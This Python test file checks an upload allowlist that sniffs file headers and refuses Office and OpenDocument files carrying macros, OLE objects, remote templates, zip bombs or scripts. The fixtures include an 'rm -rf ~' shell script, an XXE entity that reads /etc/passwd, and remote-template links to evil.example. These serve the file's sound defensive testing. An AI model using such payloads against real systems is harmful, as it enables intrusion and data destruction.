"""The upload-link allowlist: names (fold, last extension, no extension), bytes (each format's header, a
mismatch refused), zips (macros, ActiveX, OLE packages refused; the directory read from the end)."""
from __future__ import annotations

import io
import os
import zipfile

import pytest

from mnem_core import drive_types as t

ALL = list(t.CATEGORIES)


def rr_of(data: bytes):
    calls = []

    def rr(start, end):
        calls.append((start, end))
        return data[start:end]
    rr.calls = calls
    return rr


def sniff(name: str, data: bytes, types=ALL):
    ft = t.check_name(name, types)
    t.check_bytes(ft, data[: t.SNIFF_BYTES], size=len(data), read_range=rr_of(data))
    return ft


# ---- the table -----------------------------------------------------------------------------------------------

def test_THE_DEFAULT_IS_MEDIA_SIDECARS_AND_DOCUMENTS():
    assert t.DEFAULT_TYPES == ("images", "video", "audio", "sidecars", "documents")
    assert set(t.LABELS) == set(t.CATEGORIES)


@pytest.mark.parametrize("ext", ["exe", "app", "dmg", "pkg", "msi", "sh", "bat", "cmd", "ps1", "js", "jar", "py",
                                 "lnk", "iso", "html", "htm", "svg", "docm", "xlsm", "pptm", "dotm", "doc", "xls",
                                 "ppt", "rtf", "zip", "rar", "7z", "tar", "gz", "key", "pages", "numbers", "psd",
                                 "r3d", "braw", "json", "php", "scr", "com", "vbs", "hta"])
def test_NOTHING_ACTIVE_IS_IN_THE_TABLE(ext):
    assert ext not in t.extensions(ALL)
    with pytest.raises(t.TypeRefused, match="not accepted"):
        t.check_name(f"a.{ext}", ALL)


@pytest.mark.parametrize("bad", [[], "images", ["images", "executables"], None, [""]])
def test_A_BAD_CATEGORY_LIST_IS_REFUSED(bad):
    with pytest.raises(ValueError):
        t.normalize_types(bad)


def test_CATEGORIES_ARE_CANONICAL():
    assert t.normalize_types(["Documents", "images", "images"]) == ["images", "documents"]
    assert t.describe(["video", "images", "documents"]) == "images, video and documents"


# ---- names ---------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("name,ext", [
    ("clip.MOV", "mov"), ("clip.mov.", "mov"), ("clip.mov ", "mov"), ("a/b/clip.Mp4", "mp4"),
    ("x.pdf.exe", "exe"), ("x.exe.pdf", "pdf"), ("noext", None), (".bashrc", None), ("x.", None), ("", None),
    ("ｃｌｉｐ．ＭＯＶ", "mov"),                  # NFKC: full-width letters fold
])
def test_THE_LAST_EXTENSION_FOLDED(name, ext):
    assert t.extension_of(name) == ext


def test_A_DOUBLE_EXTENSION_IS_JUDGED_BY_THE_LAST():
    with pytest.raises(t.TypeRefused, match=r"\.exe files are not accepted"):
        t.check_name("contract.pdf.exe", ALL)
    assert t.check_name("A001.MOV", ["video"]).mime == "video/quicktime"


def test_NO_EXTENSION_IS_REFUSED_WITH_A_WAY_OUT():
    with pytest.raises(t.TypeRefused, match="no file extension.*rename"):
        t.check_name("IMG_0001", ALL)


def test_AN_ALLOWED_EXTENSION_OUTSIDE_THE_LINKS_CATEGORIES_IS_REFUSED():
    with pytest.raises(t.TypeRefused, match="takes images and video"):
        t.check_name("deck.pptx", ["images", "video"])


# ---- bytes ---------------------------------------------------------------------------------------------------

def ftyp(major: bytes, *compat: bytes) -> bytes:
    body = major + b"\x00\x00\x00\x00" + b"".join(compat)
    return (8 + len(body)).to_bytes(4, "big") + b"ftyp" + body + b"\x00" * 64


TIFF = b"II*\x00\x08\x00\x00\x00" + b"\x00" * 64
GOOD = {
    "a.jpg": b"\xff\xd8\xff\xe0" + b"\x00" * 64, "a.png": b"\x89PNG\r\n\x1a\n" + b"\x00" * 32,
    "a.gif": b"GIF89a" + b"\x00" * 32, "a.webp": b"RIFF\x00\x00\x00\x00WEBPVP8 " + b"\x00" * 32,
    "a.tif": TIFF, "a.bmp": b"BM" + b"\x00" * 64,
    "a.heic": ftyp(b"heic", b"mif1", b"heic"), "a.avif": ftyp(b"avif", b"mif1"),
    "a.dng": TIFF, "a.CR2": TIFF, "a.nef": b"MM\x00*" + b"\x00" * 64, "a.arw": TIFF,
    "a.orf": b"IIRO" + b"\x00" * 64, "a.rw2": b"IIU\x00" + b"\x00" * 64,
    "a.cr3": ftyp(b"crx ", b"crx ", b"isom"), "a.raf": b"FUJIFILMCCD-RAW 0201" + b"\x00" * 64,
    "a.mov": ftyp(b"qt  ", b"qt  "), "old.mov": b"\x00\x00\x00\x08wide\x00\x00\x00\x10mdat" + b"\x00" * 32,
    "a.mp4": ftyp(b"isom", b"isom", b"mp42"), "a.m4v": ftyp(b"M4V "), "a.m4a": ftyp(b"M4A "),
    "a.mxf": b"\x00" * 300 + t._MXF_KEY + b"\x00" * 64, "a.avi": b"RIFF\x00\x00\x00\x00AVI LIST" + b"\x00" * 32,
    "a.mkv": b"\x1a\x45\xdf\xa3" + b"\x00" * 32,
    "a.mts": (b"\x00\x00\x00\x00\x47" + b"\x00" * 187) * 4, "a.ts": (b"\x47" + b"\x00" * 187) * 4,
    "a.wav": b"RIFF\x00\x00\x00\x00WAVEfmt " + b"\x00" * 32, "big.bwf": b"RF64\xff\xff\xff\xffWAVEds64" + b"\x00" * 32,
    "a.aiff": b"FORM\x00\x00\x00\x00AIFFCOMM" + b"\x00" * 32, "a.mp3": b"ID3\x04" + b"\x00" * 32,
    "raw.mp3": b"\xff\xfb\x90\x00" + b"\x00" * 32, "a.aac": b"\xff\xf1\x50\x80" + b"\x00" * 32,
    "a.flac": b"fLaC" + b"\x00" * 32, "tagged.flac": b"ID3\x04\x00\x00\x00\x00\x00\x02\x00\x00fLaC" + b"\x00" * 8,
    "a.ogg": b"OggS" + b"\x00" * 32,
    "a.pdf": b"%PDF-1.7\n" + b"\x00" * 32, "late.pdf": b"\x00" * 100 + b"%PDF-1.4" + b"\x00" * 32,
    "a.cube": b"TITLE \"grade\"\nLUT_3D_SIZE 2\n0.0 0.0 0.0\n1.0 1.0 1.0\n",
    "a.srt": b"1\n00:00:01,000 --> 00:00:02,000\nHallo Welt \xe2\x80\x94 \xc3\xbc\n",
    "a.vtt": b"\xef\xbb\xbfWEBVTT\n\n00:01.000 --> 00:02.000\nhi\n",
    "a.xmp": b'<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?><x:xmpmeta xmlns:x="adobe:ns:meta/"></x:xmpmeta>',
    "a.txt": "Olafur — Berlin, 25.11.".encode("utf-8"), "a.csv": b"a,b\n1,2\n",
    "utf16.txt": "hallo".encode("utf-16"), "empty.txt": b"",
}


@pytest.mark.parametrize("name", list(GOOD))
def test_EVERY_FORMATS_REAL_HEADER_PASSES(name):
    sniff(name, GOOD[name])


EXE = b"MZ\x90\x00\x03" + b"\x00" * 200
SCRIPT = b"#!/bin/sh\nrm -rf ~\n"
HTML = b"<html><script>alert(1)</script></html>"


@pytest.mark.parametrize("name", [n for n in GOOD if not n.endswith((".txt", ".csv", ".srt", ".cube"))])
def test_AN_EXECUTABLE_UNDER_ANY_ALLOWED_NAME_IS_REFUSED(name):
    with pytest.raises(t.TypeRefused, match="contents are not"):
        sniff(name, EXE)


def test_TEXT_FORMATS_REFUSE_BINARY_BUT_A_SCRIPT_IS_JUST_TEXT():
    with pytest.raises(t.TypeRefused):
        sniff("notes.txt", EXE)
    sniff("notes.txt", SCRIPT)                # text is text — it is filed as text/plain and never run


def test_A_STILL_IMAGE_IN_A_VIDEO_NAME_IS_REFUSED():
    with pytest.raises(t.TypeRefused, match="still image"):
        sniff("a.mov", ftyp(b"heic", b"mif1"))
    with pytest.raises(t.TypeRefused):
        sniff("a.mp4", ftyp(b"crx ", b"isom"))


def test_XMP_WITH_A_DOCTYPE_IS_REFUSED():
    with pytest.raises(t.TypeRefused, match="DOCTYPE"):
        sniff("a.xmp", b'<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x:xmpmeta/>')
    with pytest.raises(t.TypeRefused):
        sniff("a.vtt", HTML)


def test_A_UTF8_SEQUENCE_CUT_BY_THE_HEAD_IS_FORGIVEN_BUT_NOT_IN_A_WHOLE_FILE():
    data = ("x" * (t.SNIFF_BYTES - 1)).encode() + "ü".encode() + b"more"
    sniff("long.txt", data)
    sniff("legacy.txt", b"caf\xe9")                   # a whole file that is not UTF-8 is read as 8-bit text
    with pytest.raises(t.TypeRefused):
        sniff("short.txt", b"abc\x00\x01")


def test_AN_EMPTY_BINARY_FILE_IS_REFUSED():
    with pytest.raises(t.TypeRefused):
        sniff("a.jpg", b"")


# ---- zips ----------------------------------------------------------------------------------------------------

def make_zip(parts: dict, first: tuple = None, compress=zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        if first:
            z.writestr(zipfile.ZipInfo(first[0]), first[1], compress_type=zipfile.ZIP_STORED)
        for n, d in parts.items():
            z.writestr(n, d, compress_type=compress)
    return buf.getvalue()


W = "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"
OFFICE_DOC = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument"
R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"


def types_xml(*extra: str, main=W) -> bytes:
    return ('<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/'
            'content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.'
            'relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>'
            f'<Override PartName="/word/document.xml" ContentType="{main}"/>' + "".join(extra) + "</Types>").encode()


def rels_xml(*rels: str) -> bytes:
    return ('<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/'
            '2006/relationships">' + "".join(rels) + "</Relationships>").encode()


ROOT_RELS = rels_xml(f'<Relationship Id="rId1" Type="{OFFICE_DOC}" Target="word/document.xml"/>')


def docx(parts=None, ct=None, compress=zipfile.ZIP_DEFLATED) -> bytes:
    p = {"[Content_Types].xml": ct or types_xml(), "_rels/.rels": ROOT_RELS,
         "word/document.xml": b"<w:document/>" + os.urandom(200_000)}
    p.update(parts or {})
    return make_zip(p, compress=compress)


def test_A_REAL_DOCX_PASSES_READING_ONLY_ITS_DIRECTORY_AND_SMALL_PARTS():
    data = docx({"word/_rels/document.xml.rels": rels_xml(
        f'<Relationship Id="h" Type="{R}hyperlink" Target="https://example.org" TargetMode="External"/>')})
    ft = t.check_name("brief.docx", ALL)
    rr = rr_of(data)
    t.check_bytes(ft, data[: t.SNIFF_BYTES], size=len(data), read_range=rr)
    assert sum(e - s for s, e in rr.calls) < len(data) / 2      # the 200 KB body was never read


@pytest.mark.parametrize("parts,ct_extra,why", [
    ({"word/vbaProject.bin": b"\xd0\xcf\x11\xe0"}, (), "macros"),
    # renamed parts are judged by their CONTENT TYPE, not their path
    ({"word/controls/ax1.xml": b"<ax/>"},
     ('<Override PartName="/word/controls/ax1.xml" ContentType="application/vnd.ms-office.activeX+xml"/>',), "ActiveX"),
    ({"word/embeddings/pkg.bin": b"\xd0\xcf\x11\xe0"},
     ('<Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.oleObject"/>',), "OLE"),
    ({"word/embeddings/Microsoft_Excel_Macro-Enabled_Worksheet1.xlsm": b"PK"},
     ('<Default Extension="xlsm" ContentType="application/vnd.ms-excel.sheet.macroEnabled.12"/>',), "macros"),
    ({"word/embeddings/old.xls": b"\xd0\xcf"}, ('<Default Extension="xls" ContentType="application/vnd.ms-excel"/>',),
     "OLE"),
    # character references and other encodings are decoded before judging
    ({}, ('<Override PartName="/x.bin" ContentType="application/vnd.ms-office.vba&#80;roject"/>',), "macros"),
])
def test_A_DOCX_CARRYING_ACTIVE_PARTS_IS_REFUSED(parts, ct_extra, why):
    with pytest.raises(t.TypeRefused, match=why):
        sniff("brief.docx", docx(parts, ct=types_xml(*ct_extra)))


def test_A_UTF16_CONTENT_TYPE_LIST_IS_STILL_READ():
    ct = types_xml(main=W.replace("wordprocessingml.document.main", "ms-word.document.macroEnabled.main"))
    ct16 = ct.decode().replace('encoding="UTF-8"', 'encoding="UTF-16"').encode("utf-16")
    with pytest.raises(t.TypeRefused, match="macros"):
        sniff("brief.docx", docx(ct=ct16))


@pytest.mark.parametrize("rel,why", [
    (f'<Relationship Id="t" Type="{R}attachedTemplate" Target="https://evil.example/x.dotm" TargetMode="External"/>',
     "outside itself"),
    (f'<Relationship Id="o" Type="{R}oleObject" Target="mhtml:https://evil.example/!x" TargetMode="External"/>', "OLE"),
    (f'<Relationship Id="v" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" '
     f'Target="stuff.bin"/>', "macros"),
])
def test_ACTIVE_OR_REMOTE_RELATIONSHIPS_ARE_REFUSED(rel, why):
    with pytest.raises(t.TypeRefused, match=why):
        sniff("brief.docx", docx({"word/_rels/settings.xml.rels": rels_xml(rel)}))


def test_A_DOCM_RENAMED_DOCX_IS_REFUSED():
    with pytest.raises(t.TypeRefused, match="macros"):
        sniff("brief.docx", docx(ct=types_xml(main="application/vnd.ms-word.document.macroEnabled.main+xml")))


def test_THE_MAIN_PART_IS_FOUND_BY_RELATIONSHIP_WHATEVER_ITS_NAME():
    ok = make_zip({"[Content_Types].xml": types_xml().replace(b"/word/document.xml", b"/word/document2.xml"),
                   "_rels/.rels": rels_xml(f'<Relationship Id="r" Type="{OFFICE_DOC}" Target="/word/document2.xml"/>'),
                   "word/document2.xml": b"<w/>"})
    sniff("brief.docx", ok)
    with pytest.raises(t.TypeRefused, match="not a .pptx"):        # a docx is not a pptx
        sniff("a.pptx", docx())


def test_A_ZIP_RENAMED_DOCX_OR_PPTX_IS_REFUSED():
    z = make_zip({"payload.exe": EXE})
    for name in ("a.docx", "a.pptx", "a.xlsx", "a.odt"):
        with pytest.raises(t.TypeRefused):
            sniff(name, z)


def test_A_TRUNCATED_ZIP_IS_REFUSED():
    with pytest.raises(t.TypeRefused, match="table of contents"):
        sniff("a.docx", docx()[:5000])


def test_A_PASSWORD_PROTECTED_DOCUMENT_SAYS_SO():
    with pytest.raises(t.TypeRefused, match="password"):
        sniff("a.docx", t._OLE_MAGIC + b"\x00" * 600)


@pytest.mark.parametrize("compress", [zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA])
def test_ONLY_STORED_OR_DEFLATED_PARTS_ARE_READ(compress):
    with pytest.raises(t.TypeRefused, match="compression"):
        sniff("a.docx", docx(compress=compress))


def test_A_ZIP_BOMB_IS_REFUSED_NOT_INFLATED():
    """A content-type list that claims 1 KB and inflates to 200 MB: the read stops at the cap."""
    import resource
    bomb = io.BytesIO()
    with zipfile.ZipFile(bomb, "w") as z:
        z.writestr("_rels/.rels", ROOT_RELS)
        z.writestr("[Content_Types].xml", b"<Types>" + b" " * 200_000_000, compress_type=zipfile.ZIP_DEFLATED)
    before = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss
    with pytest.raises(t.TypeRefused, match="too large"):
        sniff("a.docx", bomb.getvalue())
    grew = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss - before
    assert grew < 150 * 1024 * 1024                  # ru_maxrss is bytes on macOS, KiB on Linux: generous either way


def test_A_STORE_FAILURE_IS_NOT_A_VERDICT():
    data = docx()

    def flaky(start, end):
        raise ConnectionResetError("gcs")
    ft = t.check_name("a.docx", ALL)
    with pytest.raises(t.DraftReadError):
        t.check_bytes(ft, data[: t.SNIFF_BYTES], size=len(data), read_range=flaky)


def odf(kind: str, manifest_extra: str = "", content: bytes = b'<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0"/>', **extra) -> bytes:
    mime = f"application/vnd.oasis.opendocument.{kind}"
    manifest = ('<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0">'
                f'<manifest:file-entry manifest:full-path="/" manifest:media-type="{mime}"/>'
                + manifest_extra + "</manifest:manifest>").encode()
    parts = {"content.xml": content, "META-INF/manifest.xml": manifest}
    parts.update(extra)
    return make_zip(parts, first=("mimetype", mime.encode()))


def test_OPENDOCUMENT_PASSES_AND_ITS_MACROS_DO_NOT():
    sniff("a.odt", odf("text"))
    sniff("a.odp", odf("presentation"))
    with pytest.raises(t.TypeRefused):
        sniff("a.odp", odf("text"))                 # the mimetype entry must match the extension
    with pytest.raises(t.TypeRefused, match="macros"):
        sniff("a.odt", odf("text", **{"Basic/Standard/Module1.xml": b"<script/>"}))
    with pytest.raises(t.TypeRefused, match="OLE"):
        sniff("a.odt", odf("text", '<manifest:file-entry manifest:full-path="Object 1" '
                                   'manifest:media-type="application/vnd.sun.star.oleobject"/>'))


@pytest.mark.parametrize("content", [
    b'<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0">'
    b'<script:event-listener script:event-name="dom:load"/></office:document-content>',
    b'<d xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:href="vnd.sun.star.script:x.py$run?language=Python'
    b'&amp;location=share"/></d>',
    b'<d><a href="&#118;nd.sun.star.script:x"/></d>',
])
def test_OPENDOCUMENT_EVENT_SCRIPTS_ARE_REFUSED(content):
    with pytest.raises(t.TypeRefused, match="script"):
        sniff("a.odt", odf("text", content=content))


def test_A_ZIP_WITHOUT_A_RANGE_READER_IS_REFUSED_NOT_WAVED_THROUGH():
    ft = t.check_name("a.docx", ALL)
    assert t.needs_range(ft) and not t.needs_range(t.check_name("a.pdf", ALL))
    with pytest.raises(t.TypeRefused):
        t.check_bytes(ft, docx()[: t.SNIFF_BYTES], size=len(docx()))


# ---- what real cameras and old subtitles send (the review of 2026-11-26) ------------------------------------

@pytest.mark.parametrize("name,data", [
    ("IMG_0001.HIF", ftyp(b"heix", b"mif1", b"heix")), ("a.nrw", TIFF), ("a.iiq", b"IIII" + b"\x00" * 64),
    ("a.mrw", b"\x00MRM" + b"\x00" * 64), ("a.x3f", b"FOVb" + b"\x00" * 64),
    ("a.crw", b"II\x1a\x00\x00\x00HEAPCCDR" + b"\x00" * 32), ("a.rwl", b"IIU\x00" + b"\x00" * 64),
    ("VID.insv", ftyp(b"avc1")), ("GL010001.LRV", ftyp(b"mp41")), ("a.mpg", b"\x00\x00\x01\xba" + b"\x00" * 64),
    ("MOV001.MOD", b"\x00\x00\x01\xba" + b"\x00" * 64), ("MOV001.TOD", (b"\x47" + b"\x00" * 187) * 4),
    ("frag.mp4", b"\x00\x00\x00\x18stypmsdh" + b"\x00" * 64),
    ("C0001M01.XML", b'<?xml version="1.0" encoding="UTF-8"?>\n<NonRealTimeMeta/>'),
    ("IMG_0001.AAE", b'<?xml version="1.0"?><plist version="1.0"><dict/></plist>'),
    ("C0001.THM", b"\xff\xd8\xff\xe0" + b"\x00" * 64), ("00000.CPI", b"HDMV0100" + b"\x00" * 64),
    ("00000.MPL", b"MPLS0200" + b"\x00" * 64), ("INDEX.BDM", b"INDX0100" + b"\x00" * 64),
    ("cp1252.srt", b"1\n00:00:01,000 --> 00:00:02,000\nCaf\xe9 \x96 na\xefve\n"),
    ("utf16nobom.srt", "1\n00:00:01,000 --> 00:00:02,000\nhallo\n".encode("utf-16-le")),
    ("dos.csv", b"a,b\r\n1,2\r\n\x1a"), ("padded.mp3", b"\x00" * 100 + b"\xff\xfb\x90\x00" + b"\x00" * 32),
    ("junk.pdf", b"\x00" * 5000 + b"%PDF-1.4" + b"\x00" * 32),
    ("runin.mxf", b"\x00" * 65500 + t._MXF_KEY + b"\x00" * 64),
])
def test_REAL_CAMERA_AND_LEGACY_FILES_PASS(name, data):
    sniff(name, data)


def test_A_FLAC_WITH_COVER_ART_PAST_THE_HEAD_IS_READ_WHERE_IT_STARTS():
    tag = 200_000
    size = bytes([(tag >> 21) & 0x7F, (tag >> 14) & 0x7F, (tag >> 7) & 0x7F, tag & 0x7F])
    data = b"ID3\x04\x00\x00" + size + b"\x00" * tag + b"fLaC" + b"\x00" * 64
    sniff("cover.flac", data)
    with pytest.raises(t.TypeRefused):
        sniff("cover.flac", data.replace(b"fLaC", b"MZ\x90\x00"))


def test_XML_WITH_A_DOCTYPE_OR_BINARY_IS_REFUSED():
    with pytest.raises(t.TypeRefused, match="DOCTYPE"):
        sniff("a.xml", b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e "x">]><x/>')
    with pytest.raises(t.TypeRefused):
        sniff("a.xml", EXE)


# ---- the second review (2026-11-26) ---------------------------------------------------------------------------

def test_A_BIG_DECKS_MANY_SMALL_READS_BECOME_FEW_FETCHES():
    parts = {"[Content_Types].xml": types_xml(), "_rels/.rels": ROOT_RELS, "word/document.xml": b"<w/>"}
    for k in range(600):
        parts[f"word/slides/s{k}.xml"] = os.urandom(2000)
        parts[f"word/slides/_rels/s{k}.xml.rels"] = rels_xml()
    data = make_zip(parts)
    rr = rr_of(data)
    t.check_bytes(t.check_name("a.docx", ALL), data[: t.SNIFF_BYTES], size=len(data), read_range=rr)
    assert len(rr.calls) <= len(data) // t._READ_BLOCK + 2           # each block fetched once


@pytest.mark.parametrize("rel,ct,why", [
    (f'<Relationship Id="a" Type="{R}aFChunk" Target="chunk.rtf"/>', '<Default Extension="rtf" ContentType="application/rtf"/>', "macros|OLE"),
    ("", '<Default Extension="mht" ContentType="message/rfc822"/>', "OLE"),
    (f'<Relationship Id="m" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="m.xml"/>', "", "macros"),
    ("", '<Override PartName="/xl/macrosheets/sheet1.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/>', "macros"),
])
def test_ALTCHUNK_AND_XLM_MACRO_SHEETS_ARE_REFUSED(rel, ct, why):
    parts = {"word/_rels/document.xml.rels": rels_xml(rel)} if rel else {}
    with pytest.raises(t.TypeRefused, match=why):
        sniff("brief.docx", docx(parts, ct=types_xml(ct) if ct else None))


def test_A_NAMESPACED_ATTRIBUTE_NEVER_STANDS_IN_FOR_THE_REAL_ONE():
    rel = (f'<Relationship xmlns:x="urn:x" Id="o" Type="{R}oleObject" x:Type="{R}image" Target="o.bin"/>')
    with pytest.raises(t.TypeRefused, match="OLE"):
        sniff("brief.docx", docx({"word/_rels/document.xml.rels": rels_xml(rel)}))
    remote = (f'<Relationship xmlns:x="urn:x" Id="t" Type="{R}attachedTemplate" Target="https://evil.example/t.dotm" '
              f'TargetMode="External" x:TargetMode="Internal"/>')
    with pytest.raises(t.TypeRefused, match="outside"):
        sniff("brief.docx", docx({"word/_rels/settings.xml.rels": rels_xml(remote)}))


def test_TWO_PARTS_OF_ONE_NAME_ARE_REFUSED():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        import warnings
        warnings.simplefilter("ignore")
        for n, d in (("[Content_Types].xml", types_xml()), ("_rels/.rels", ROOT_RELS), ("word/document.xml", b"<w/>"),
                     ("word/_rels/document.xml.rels", rels_xml()), ("WORD/_rels/document.xml.rels", rels_xml())):
            z.writestr(n, d)
    with pytest.raises(t.TypeRefused, match="same name"):
        sniff("brief.docx", buf.getvalue())


@pytest.mark.parametrize("rel", [
    f'<Relationship Id="t" Type="{R}attachedTemplate" Target="file:///C:/Users/x/Templates/Letterhead.dotx" TargetMode="External"/>',
    f'<Relationship Id="v" Type="{R}video" Target="https://www.youtube.com/embed/x" TargetMode="External"/>',
    f'<Relationship Id="i" Type="{R}image" Target="https://example.org/a.png" TargetMode="External"/>',
])
def test_LOCAL_TEMPLATES_AND_LINKED_MEDIA_PASS(rel):
    sniff("brief.docx", docx({"word/_rels/settings.xml.rels": rels_xml(rel)}))


@pytest.mark.parametrize("target", ["file://server/share/t.dotm", "\\\\\\\\server\\\\share\\\\t.dotm", "https://x.example/t.dotm"])
def test_A_TEMPLATE_ON_A_SHARE_OR_THE_WEB_IS_REFUSED(target):
    rel = f'<Relationship Id="t" Type="{R}attachedTemplate" Target="{target}" TargetMode="External"/>'
    with pytest.raises(t.TypeRefused, match="outside"):
        sniff("brief.docx", docx({"word/_rels/settings.xml.rels": rels_xml(rel)}))


def test_AN_EMBEDDED_PACKAGE_MUST_BE_AN_OFFICE_DOCUMENT():
    rel = f'<Relationship Id="p" Type="{R}package" Target="embeddings/x.bin"/>'
    with pytest.raises(t.TypeRefused, match="package"):
        sniff("brief.docx", docx({"word/_rels/document.xml.rels": rels_xml(rel), "word/embeddings/x.bin": EXE},
                                 ct=types_xml('<Default Extension="bin" ContentType="application/octet-stream"/>')))
    ok = f'<Relationship Id="p" Type="{R}package" Target="../word/embeddings/chart.xlsx"/>'
    sniff("brief.docx", docx({"word/_rels/document.xml.rels": rels_xml(ok), "word/embeddings/chart.xlsx": b"PK"},
                             ct=types_xml('<Default Extension="xlsx" ContentType="application/vnd.openxmlformats-'
                                          'officedocument.spreadsheetml.sheet"/>')))


def test_A_MAIN_PART_TARGET_WITH_DOT_SLASH_IS_FOUND():
    ok = make_zip({"[Content_Types].xml": types_xml(),
                   "_rels/.rels": rels_xml(f'<Relationship Id="r" Type="{OFFICE_DOC}" Target="./word/document.xml"/>'),
                   "word/document.xml": b"<w/>"})
    sniff("brief.docx", ok)


def test_ODF_SUB_DOCUMENTS_AND_UNLISTED_OLE_ARE_JUDGED():
    listener = (b'<d xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0"><script:event-listener/></d>')
    with pytest.raises(t.TypeRefused, match="script"):
        sniff("a.odt", odf("text", **{"Object 1/content.xml": listener}))
    with pytest.raises(t.TypeRefused, match="macros"):
        sniff("a.odt", odf("text", **{"Object 1/Basic/Standard/M.xml": b"<x/>"}))
    with pytest.raises(t.TypeRefused, match="OLE"):
        sniff("a.odt", odf("text", **{"Object 2": t._OLE_MAGIC + b"\x00" * 64}))
    sniff("a.odt", odf("text", **{"ObjectReplacements/Object 1": b"\x89PNG", "Object 1/content.xml": b"<x/>"}))
    with pytest.raises(t.TypeRefused, match="script"):
        sniff("a.odt", odf("text", content=b'<d xmlns:x="http://www.w3.org/1999/xlink"><a x:href="\xe2\x80\x8b'
                                           b'vnd.sun.star.script%3Ax"/></d>'))
    sniff("a.odt", odf("text", content=b'<d xmlns:o="urn:o"><a o:name="macro: notes"/></d>'))


def test_AN_APPLE_AAE_PLIST_PASSES_BUT_NOT_ANOTHER_DOCTYPE():
    aae = (b'<?xml version="1.0" encoding="UTF-8"?>\n' + t._APPLE_PLIST_DOCTYPE.encode()
           + b'\n<plist version="1.0"><dict><key>adjustmentFormatIdentifier</key><string>com.apple.photo</string>'
           b'</dict></plist>')
    sniff("IMG_0001.AAE", aae)
    with pytest.raises(t.TypeRefused):
        sniff("x.aae", aae.replace(b'.dtd">', b'.dtd" [<!ENTITY e "x">]>'))
    with pytest.raises(t.TypeRefused):
        sniff("x.xml", aae)                          # only .aae is a plist


def test_RIFX_WAV_PASSES():
    sniff("be.wav", b"RIFX\x00\x00\x00\x00WAVEfmt " + b"\x00" * 32)
